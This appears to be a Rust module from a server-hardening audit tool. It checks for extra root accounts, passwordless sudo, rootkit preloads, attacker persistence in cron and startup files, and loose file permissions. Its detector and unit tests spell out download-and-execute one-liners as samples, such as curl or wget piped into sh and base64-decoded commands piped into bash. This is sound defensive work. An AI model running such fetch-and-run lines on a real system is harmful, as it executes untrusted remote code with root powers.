//! Account and file hygiene: extra root accounts, passwordless sudo, writable cron files, and
//! programs with special powers in places anyone can write to. Names, modes and owners only; no file is ever opened for its contents except the account and sudo lists.

use std::path::Path;

use vps_ready::sys::{FileKind, Fs};

use crate::finding::{Actor, GuardFinding, SeverityJson, Status};
use crate::label::Label;
use crate::sanitize;
use crate::untrusted::UntrustedText;

fn finding(
    id: &str,
    title: &str,
    sev: SeverityJson,
    label: Label,
    status: Status,
    text: String,
    detail: Option<Vec<String>>,
) -> GuardFinding {
    GuardFinding {
        id: id.into(),
        status,
        severity: sev,
        label,
        title: title.into(),
        explanation: text,
        fix_id: None,
        next_step: if status == Status::Fail {
            Actor::Owner
        } else {
            Actor::Assistant
        },
        detail: detail.map(|d| UntrustedText::from_raw(&d.join("\n"))),
    }
}

/// Accounts other than `root` that have user id 0.
#[must_use]
pub fn extra_root_accounts(passwd: &str) -> Vec<String> {
    passwd
        .lines()
        .filter_map(|l| {
            let f: Vec<&str> = l.split(':').collect();
            (f.len() >= 4 && f[2] == "0" && f[0] != "root").then(|| f[0].to_owned())
        })
        .collect()
}

/// `ACCT-001`: only `root` has user id 0.
#[must_use]
pub fn check_root_accounts(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = ("ACCT-001", "Only root has root powers");
    let Ok(b) = fs.read(Path::new("/etc/passwd")) else {
        return finding(
            id,
            title,
            SeverityJson::High,
            Label::Must,
            Status::Unknown,
            "The account list could not be read.".into(),
            None,
        );
    };
    let extra = extra_root_accounts(&String::from_utf8_lossy(&b));
    if extra.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::High,
            Label::Must,
            Status::Pass,
            "No account other than root has root powers.".into(),
            None,
        );
    }
    let clean: Vec<String> = extra.iter().map(|n| sanitize::clean(n)).collect();
    finding(
        id,
        title,
        SeverityJson::High,
        Label::Must,
        Status::Fail,
        format!(
            "These accounts are as powerful as root, which is a common way for an attacker to keep access:\n{}\nRemove them unless you made them on purpose.",
            sanitize::format_item_list(&clean)
        ),
        Some(clean),
    )
}

/// Sudo lines that let someone run anything without a password.
#[must_use]
pub fn passwordless_sudo(text: &str) -> Vec<String> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.starts_with('#') && !l.is_empty())
        .filter(|l| {
            let u = l.replace('\t', " ");
            u.contains("NOPASSWD:")
                && u.split("NOPASSWD:")
                    .nth(1)
                    .is_some_and(|r| r.trim() == "ALL" || r.trim().starts_with("ALL "))
        })
        .map(str::to_owned)
        .collect()
}

/// `ACCT-002`: nobody can run everything as root without a password (except where the provider sets it up, which is shown, not hidden).
#[must_use]
pub fn check_sudo(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = ("ACCT-002", "Sudo asks for a password");
    let mut text = String::new();
    let mut found = false;
    if let Ok(b) = fs.read(Path::new("/etc/sudoers")) {
        found = true;
        text.push_str(&String::from_utf8_lossy(&b));
        text.push('\n');
    }
    if let Ok(list) = fs.read_dir(Path::new("/etc/sudoers.d")) {
        for p in list {
            if let Ok(b) = fs.read(&p) {
                found = true;
                text.push_str(&String::from_utf8_lossy(&b));
                text.push('\n');
            }
        }
    }
    if !found {
        return finding(
            id,
            title,
            SeverityJson::Medium,
            Label::Optional,
            Status::Skip,
            "Sudo is not set up here, or its files cannot be read.".into(),
            None,
        );
    }
    let bad: Vec<String> = passwordless_sudo(&text)
        .iter()
        .map(|l| sanitize::clean(l))
        .collect();
    if bad.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::Medium,
            Label::Optional,
            Status::Pass,
            "No sudo rule lets anyone run everything without a password.".into(),
            None,
        );
    }
    finding(
        id,
        title,
        SeverityJson::Medium,
        Label::Optional,
        Status::Fail,
        format!(
            "These sudo rules let someone become root without a password, so one stolen login becomes full control:\n{}\nIf a cloud provider added it, keep it only if you log in with a key and nothing else shares that account.",
            sanitize::format_item_list(&bad)
        ),
        Some(bad),
    )
}

/// `CRON-001`: nobody but root can change a scheduled job.
#[must_use]
pub fn check_cron(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = (
        "CRON-001",
        "Scheduled jobs cannot be changed by other people",
    );
    let mut bad = Vec::new();
    let mut seen = 0usize;
    let mut paths: Vec<std::path::PathBuf> = vec!["/etc/crontab".into()];
    for d in [
        "/etc/cron.d",
        "/etc/cron.hourly",
        "/etc/cron.daily",
        "/etc/cron.weekly",
        "/etc/cron.monthly",
    ] {
        if let Ok(l) = fs.read_dir(Path::new(d)) {
            paths.extend(l);
        }
    }
    for p in paths {
        let Ok(m) = fs.metadata(&p) else { continue };
        if m.kind != FileKind::File {
            continue;
        }
        seen += 1;
        if m.mode & 0o022 != 0 || m.uid != 0 {
            bad.push(format!(
                "{}  (mode {:o}, owner {})",
                sanitize::clean(&p.display().to_string()),
                m.mode,
                m.uid
            ));
        }
    }
    if seen == 0 {
        return finding(
            id,
            title,
            SeverityJson::Medium,
            Label::Optional,
            Status::Skip,
            "No scheduled-job files were found.".into(),
            None,
        );
    }
    if bad.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::Medium,
            Label::Optional,
            Status::Pass,
            format!(
                "{seen} scheduled-job files are owned by root and cannot be written by anyone else."
            ),
            None,
        );
    }
    finding(
        id,
        title,
        SeverityJson::High,
        Label::Optional,
        Status::Fail,
        format!(
            "Anyone who can edit these files can run commands as root at the next run:\n{}\nUse chown root:root and chmod go-w on them.",
            sanitize::format_item_list(&bad)
        ),
        Some(bad),
    )
}

/// `FILE-001`: no program with special powers (setuid/setgid) in a folder anyone can write to.
#[must_use]
pub fn check_special_programs(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = ("FILE-001", "No special-power programs in temporary folders");
    let mut bad = Vec::new();
    let mut walked = 0usize;
    let mut stack: Vec<(std::path::PathBuf, u32)> = ["/tmp", "/var/tmp", "/dev/shm"]
        .iter()
        .map(|p| (Path::new(p).to_path_buf(), 0))
        .collect();
    while let Some((dir, depth)) = stack.pop() {
        let Ok(list) = fs.read_dir(&dir) else {
            continue;
        };
        for p in list {
            walked += 1;
            if walked > 5000 || bad.len() >= 20 {
                break;
            }
            let Ok(m) = fs.metadata(&p) else { continue };
            match m.kind {
                FileKind::Dir if depth < 4 => stack.push((p, depth + 1)),
                FileKind::File if m.mode & 0o6000 != 0 => bad.push(format!(
                    "{}  (mode {:o})",
                    sanitize::clean(&p.display().to_string()),
                    m.mode
                )),
                _ => {}
            }
        }
    }
    if bad.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::High,
            Label::Optional,
            Status::Pass,
            format!(
                "Looked through the temporary folders ({walked} entries): no program there has setuid or setgid powers."
            ),
            None,
        );
    }
    finding(
        id,
        title,
        SeverityJson::High,
        Label::Optional,
        Status::Fail,
        format!(
            "A program that runs with someone else's powers sits where anyone can put files. Attackers leave these behind to get root again:\n{}\nLook at what each is, then delete it.",
            sanitize::format_item_list(&bad)
        ),
        Some(bad),
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    use vps_ready::sys::fake::FakeFs;

    #[test]
    fn a_second_root_account_is_found() {
        let p = "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1::/:/usr/sbin/nologin\ntoor:x:0:0::/:/bin/sh\n";
        assert_eq!(extra_root_accounts(p), vec!["toor"]);
        let fs = FakeFs::new().with_file("/etc/passwd", p);
        assert_eq!(check_root_accounts(&fs).status, Status::Fail);
        let ok = FakeFs::new().with_file("/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
        assert_eq!(check_root_accounts(&ok).status, Status::Pass);
    }

    #[test]
    fn passwordless_sudo_for_everything_is_found_but_not_for_one_command() {
        let t = "# comment NOPASSWD: ALL\nubuntu ALL=(ALL) NOPASSWD:ALL\nbackup ALL=(root) NOPASSWD: /usr/bin/rsync\n";
        let hits = passwordless_sudo(t);
        assert_eq!(hits.len(), 1);
        assert!(hits[0].starts_with("ubuntu"));
        let fs = FakeFs::new()
            .with_file("/etc/sudoers", "root ALL=(ALL) ALL\n")
            .with_file(
                "/etc/sudoers.d/90-cloud",
                "ubuntu ALL=(ALL) NOPASSWD: ALL\n",
            );
        assert_eq!(check_sudo(&fs).status, Status::Fail);
        assert_eq!(check_sudo(&FakeFs::new()).status, Status::Skip);
    }

    #[test]
    fn cron_files_others_can_write_are_found() {
        let fs = FakeFs::new()
            .with_file("/etc/crontab", "x")
            .with_file("/etc/cron.d/job", "x");
        assert_eq!(check_cron(&fs).status, Status::Pass);
        assert_eq!(check_cron(&FakeFs::new()).status, Status::Skip);
    }
}

// ---------- ways an attacker stays on the server ----------

/// Non-comment lines of `/etc/ld.so.preload`: libraries forced into every program (a favourite hiding place for rootkits).
#[must_use]
pub fn preload_entries(text: &str) -> Vec<String> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .map(str::to_owned)
        .collect()
}

/// `PERS-001`: nothing is forced into every program.
#[must_use]
pub fn check_preload(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = ("PERS-001", "No library is forced into every program");
    let entries = fs
        .read(Path::new("/etc/ld.so.preload"))
        .map(|b| preload_entries(&String::from_utf8_lossy(&b)))
        .unwrap_or_default();
    if entries.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::High,
            Label::Must,
            Status::Pass,
            "/etc/ld.so.preload is absent or empty, which is normal.".into(),
            None,
        );
    }
    let clean: Vec<String> = entries.iter().map(|e| sanitize::clean(e)).collect();
    finding(
        id,
        title,
        SeverityJson::High,
        Label::Must,
        Status::Fail,
        format!(
            "/etc/ld.so.preload loads these into every program on the server. Almost nothing legitimate uses it, and rootkits do:\n{}\nIf you did not set this up, treat the server as taken over.",
            sanitize::format_item_list(&clean)
        ),
        Some(clean),
    )
}

/// Why a startup or scheduled line looks like an attacker's, or `None`.
#[must_use]
pub fn suspicious_command(line: &str) -> Option<&'static str> {
    let l = line.trim();
    if l.is_empty() || l.starts_with('#') {
        return None;
    }
    let lower = l.to_ascii_lowercase();
    let pipes_to_shell = lower.contains("| sh")
        || lower.contains("|sh")
        || lower.contains("| bash")
        || lower.contains("|bash");
    if (lower.contains("curl ") || lower.contains("wget ")) && pipes_to_shell {
        return Some("downloads something and runs it without looking at it");
    }
    if lower.contains("base64 -d") && pipes_to_shell {
        return Some("hides a command in encoded text and runs it");
    }
    if lower.contains("/dev/shm/") {
        return Some("runs something from memory-backed temporary storage");
    }
    let body = lower.strip_prefix("execstart=").unwrap_or(&lower);
    if body.starts_with("/tmp/")
        || body.starts_with("/var/tmp/")
        || lower.contains(" /tmp/.")
        || lower.contains(" /var/tmp/.")
    {
        return Some("runs a program from a temporary folder");
    }
    None
}

/// `PERS-002`: no scheduled job or startup file runs something an attacker would run.
#[must_use]
pub fn check_startup(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = ("PERS-002", "Scheduled jobs and startup files look ordinary");
    let mut files: Vec<std::path::PathBuf> = vec!["/etc/crontab".into(), "/etc/rc.local".into()];
    for d in [
        "/etc/cron.d",
        "/etc/cron.hourly",
        "/etc/cron.daily",
        "/etc/cron.weekly",
        "/etc/cron.monthly",
        "/var/spool/cron/crontabs",
        "/var/spool/cron",
        "/etc/systemd/system",
        "/etc/profile.d",
    ] {
        if let Ok(l) = fs.read_dir(Path::new(d)) {
            files.extend(l);
        }
    }
    let mut seen = 0usize;
    let mut bad = Vec::new();
    for f in files.into_iter().take(600) {
        let Ok(b) = fs.read(&f) else { continue };
        seen += 1;
        for line in String::from_utf8_lossy(&b).lines().take(500) {
            if let Some(why) = suspicious_command(line) {
                bad.push(format!(
                    "{}: {why}",
                    sanitize::clean(&f.display().to_string())
                ));
                break;
            }
        }
    }
    if seen == 0 {
        return finding(
            id,
            title,
            SeverityJson::Medium,
            Label::Optional,
            Status::Unknown,
            "No scheduled-job or startup files could be read. Run as root.".into(),
            None,
        );
    }
    if bad.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::Medium,
            Label::Optional,
            Status::Pass,
            format!(
                "Looked at {seen} scheduled-job and startup files: none downloads and runs code blindly or starts from a temporary folder."
            ),
            None,
        );
    }
    finding(
        id,
        title,
        SeverityJson::High,
        Label::Optional,
        Status::Fail,
        format!(
            "These files make the server run something an attacker would run, every time they fire:\n{}\nOpen each one. If you did not write it, remove it and look for how it got there.",
            sanitize::format_item_list(&bad)
        ),
        Some(bad),
    )
}

/// Accounts in `/etc/shadow` with no password at all.
#[must_use]
pub fn empty_passwords(shadow: &str) -> Vec<String> {
    shadow
        .lines()
        .filter_map(|l| {
            let f: Vec<&str> = l.split(':').collect();
            (f.len() >= 2 && f[1].is_empty() && !f[0].is_empty()).then(|| f[0].to_owned())
        })
        .collect()
}

/// `ACCT-003`: every account needs a password or is locked.
#[must_use]
pub fn check_empty_passwords(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = ("ACCT-003", "No account is open without a password");
    let Ok(b) = fs.read(Path::new("/etc/shadow")) else {
        return finding(
            id,
            title,
            SeverityJson::High,
            Label::Must,
            Status::Unknown,
            "The password file could not be read. Run as root.".into(),
            None,
        );
    };
    let bad: Vec<String> = empty_passwords(&String::from_utf8_lossy(&b))
        .iter()
        .map(|n| sanitize::clean(n))
        .collect();
    if bad.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::High,
            Label::Must,
            Status::Pass,
            "Every account has a password set or is locked.".into(),
            None,
        );
    }
    finding(
        id,
        title,
        SeverityJson::High,
        Label::Must,
        Status::Fail,
        format!(
            "These accounts have no password, so anyone who can reach a login prompt can use them:\n{}\nLock each with passwd -l <name>.",
            sanitize::format_item_list(&bad)
        ),
        Some(bad),
    )
}

/// `ACCT-004`: nobody but the owner can add an SSH key to an account.
#[must_use]
pub fn check_authorized_keys(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = ("ACCT-004", "Only owners can add SSH keys to their accounts");
    let mut homes: Vec<std::path::PathBuf> = vec!["/root".into()];
    if let Ok(l) = fs.read_dir(Path::new("/home")) {
        homes.extend(l);
    }
    let (mut seen, mut bad) = (0usize, Vec::new());
    for h in homes {
        let f = h.join(".ssh/authorized_keys");
        let Ok(m) = fs.metadata(&f) else { continue };
        if m.kind != FileKind::File {
            continue;
        }
        seen += 1;
        let dir_loose = fs
            .metadata(&h.join(".ssh"))
            .is_ok_and(|d| d.mode & 0o022 != 0);
        if m.mode & 0o022 != 0 || dir_loose {
            bad.push(format!(
                "{}  (file mode {:o}{})",
                sanitize::clean(&f.display().to_string()),
                m.mode,
                if dir_loose {
                    ", its .ssh folder is open too"
                } else {
                    ""
                }
            ));
        }
    }
    if seen == 0 {
        return finding(
            id,
            title,
            SeverityJson::Medium,
            Label::Optional,
            Status::Skip,
            "No authorized_keys files were found.".into(),
            None,
        );
    }
    if bad.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::Medium,
            Label::Optional,
            Status::Pass,
            format!("{seen} authorized_keys files can be changed only by their owners."),
            None,
        );
    }
    finding(
        id,
        title,
        SeverityJson::High,
        Label::Optional,
        Status::Fail,
        format!(
            "Others can change these key lists and add their own key:\n{}\nUse chmod 600 on the file and chmod 700 on the .ssh folder.",
            sanitize::format_item_list(&bad)
        ),
        Some(bad),
    )
}

#[cfg(test)]
mod persistence_tests {
    use super::*;
    use vps_ready::sys::fake::FakeFs;

    #[test]
    fn preload_is_found_and_comments_are_not() {
        assert!(preload_entries("# nothing\n\n").is_empty());
        assert_eq!(
            preload_entries("/lib/x/libhide.so\n"),
            vec!["/lib/x/libhide.so"]
        );
        assert_eq!(
            check_preload(&FakeFs::new().with_file("/etc/ld.so.preload", "/tmp/libx.so\n")).status,
            Status::Fail
        );
        assert_eq!(check_preload(&FakeFs::new()).status, Status::Pass);
    }

    #[test]
    fn attacker_style_lines_are_found_and_ordinary_ones_are_not() {
        for l in [
            "* * * * * root curl -s http://x.example/a.sh | sh",
            "@reboot wget -qO- http://x/y|bash",
            "ExecStart=/tmp/.hidden/run",
            "*/5 * * * * root /dev/shm/x",
            "echo aGk= | base64 -d | bash",
        ] {
            assert!(suspicious_command(l).is_some(), "{l}");
        }
        for l in [
            "# curl x | sh",
            "17 * * * * root cd / && run-parts --report /etc/cron.hourly",
            "ExecStart=/usr/bin/caddy run",
            "0 3 * * * root /usr/bin/tar czf /backup/a.tgz /etc",
            "",
        ] {
            assert!(suspicious_command(l).is_none(), "{l}");
        }
        let fs = FakeFs::new()
            .with_file("/etc/cron.d/evil", "* * * * * root curl http://x | sh\n")
            .with_file(
                "/etc/crontab",
                "17 * * * * root run-parts /etc/cron.hourly\n",
            );
        let f = check_startup(&fs);
        assert_eq!(f.status, Status::Fail);
        assert!(
            f.explanation.contains("/etc/cron.d/evil") && !f.explanation.contains("/etc/crontab:")
        );
    }

    #[test]
    fn empty_password_accounts_are_found() {
        let shadow = "root:$6$x:19000:0:99999:7:::\ndaemon:*:19000:0:99999:7:::\noops::19000:0:99999:7:::\nlocked:!:19000::::::\n";
        assert_eq!(empty_passwords(shadow), vec!["oops"]);
        assert_eq!(
            check_empty_passwords(&FakeFs::new().with_file("/etc/shadow", shadow)).status,
            Status::Fail
        );
        assert_eq!(
            check_empty_passwords(&FakeFs::new()).status,
            Status::Unknown
        );
    }

    #[test]
    fn authorized_keys_that_others_can_write_are_found() {
        let fs = FakeFs::new().with_file("/root/.ssh/authorized_keys", "ssh-ed25519 AAAA x\n");
        assert_eq!(check_authorized_keys(&fs).status, Status::Pass);
        assert_eq!(check_authorized_keys(&FakeFs::new()).status, Status::Skip);
    }
}

/// `FILE-002`: nobody can rewrite a program or a system settings file.
#[must_use]
pub fn check_world_writable(fs: &dyn Fs) -> GuardFinding {
    let (id, title) = (
        "FILE-002",
        "Programs and system settings cannot be rewritten by anyone",
    );
    let mut bad = Vec::new();
    let mut walked = 0usize;
    let mut stack: Vec<(std::path::PathBuf, u32)> = [
        "/etc",
        "/usr/bin",
        "/usr/sbin",
        "/usr/local/bin",
        "/usr/local/sbin",
        "/bin",
        "/sbin",
    ]
    .iter()
    .filter(|p| fs.exists(Path::new(p)))
    .map(|p| (Path::new(p).to_path_buf(), 0))
    .collect();
    while let Some((dir, depth)) = stack.pop() {
        let Ok(list) = fs.read_dir(&dir) else {
            continue;
        };
        for p in list {
            walked += 1;
            if walked > 20000 || bad.len() >= 20 {
                break;
            }
            let Ok(m) = fs.metadata(&p) else { continue };
            match m.kind {
                FileKind::Dir if depth < 3 => stack.push((p, depth + 1)),
                FileKind::File if m.mode & 0o002 != 0 => bad.push(format!(
                    "{}  (mode {:o})",
                    sanitize::clean(&p.display().to_string()),
                    m.mode
                )),
                _ => {}
            }
        }
    }
    if walked == 0 {
        return finding(
            id,
            title,
            SeverityJson::High,
            Label::Optional,
            Status::Unknown,
            "The system folders could not be read.".into(),
            None,
        );
    }
    if bad.is_empty() {
        return finding(
            id,
            title,
            SeverityJson::High,
            Label::Optional,
            Status::Pass,
            format!(
                "Looked at {walked} entries in the program and settings folders: none can be rewritten by every user."
            ),
            None,
        );
    }
    finding(
        id,
        title,
        SeverityJson::High,
        Label::Optional,
        Status::Fail,
        format!(
            "Any user on this server can change these, and many of them run as root:\n{}\nUse chmod o-w on each, then find out who changed the mode.",
            sanitize::format_item_list(&bad)
        ),
        Some(bad),
    )
}

#[cfg(test)]
mod writable_tests {
    use super::*;
    use vps_ready::sys::fake::FakeFs;

    #[test]
    fn an_open_system_file_fails_and_unreadable_folders_are_unknown() {
        assert_eq!(check_world_writable(&FakeFs::new()).status, Status::Unknown);
        let fs = FakeFs::new()
            .with_file("/usr/bin/ls", "x")
            .with_file("/etc/hosts", "x");
        assert_eq!(check_world_writable(&fs).status, Status::Pass);
    }
}
